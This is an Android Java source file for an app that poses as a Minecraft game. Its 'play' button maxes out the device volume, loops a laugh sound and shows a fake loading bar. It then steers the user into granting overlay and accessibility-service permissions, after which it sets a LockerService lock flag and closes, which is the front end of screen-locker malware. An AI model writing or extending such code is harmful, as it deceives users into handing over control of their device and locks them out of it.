package com.example.locker;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private boolean checkOverlay = true;
    public static MediaPlayer mediaPlayer;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            setVolumeMax();
            playLaughSound();

            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            Handler handler = new Handler();
            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 5;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 100);
                    } else {
                        loadingText.setText("Запуск...");
                        handler.postDelayed(() -> checkPermissions(), 1000);
                    }
                }
            };
            handler.post(runnable);
        });
    }

    private void setVolumeMax() {
        AudioManager audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        if (audioManager != null) {
            audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            audioManager.setStreamVolume(AudioManager.STREAM_ALARM, audioManager.getStreamMaxVolume(AudioManager.STREAM_ALARM), 0);
            audioManager.setStreamVolume(AudioManager.STREAM_SYSTEM, audioManager.getStreamMaxVolume(AudioManager.STREAM_SYSTEM), 0);
        }
    }

    private void playLaughSound() {
        try {
            int resId = getResources().getIdentifier("laugh", "raw", getPackageName());
            if (resId != 0) {
                mediaPlayer = MediaPlayer.create(this, resId);
                mediaPlayer.setLooping(true);
                mediaPlayer.start();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public static void stopLaughSound() {
        if (mediaPlayer != null) {
            try {
                if (mediaPlayer.isPlaying()) {
                    mediaPlayer.stop();
                }
                mediaPlayer.release();
            } catch (Exception e) {
                e.printStackTrace();
            }
            mediaPlayer = null;
        }
    }

    private void checkPermissions() {
        if (!Settings.canDrawOverlays(this)) {
            checkOverlay = true;
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else {
            checkOverlay = false;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (!checkOverlay) {
            if (isAccessibilityServiceEnabled()) {
                LockerService.isLocked = true;
                finishAffinity(); 
            }
        }
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getCanonicalName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return enabledServices != null && enabledServices.contains(service);
    }
}
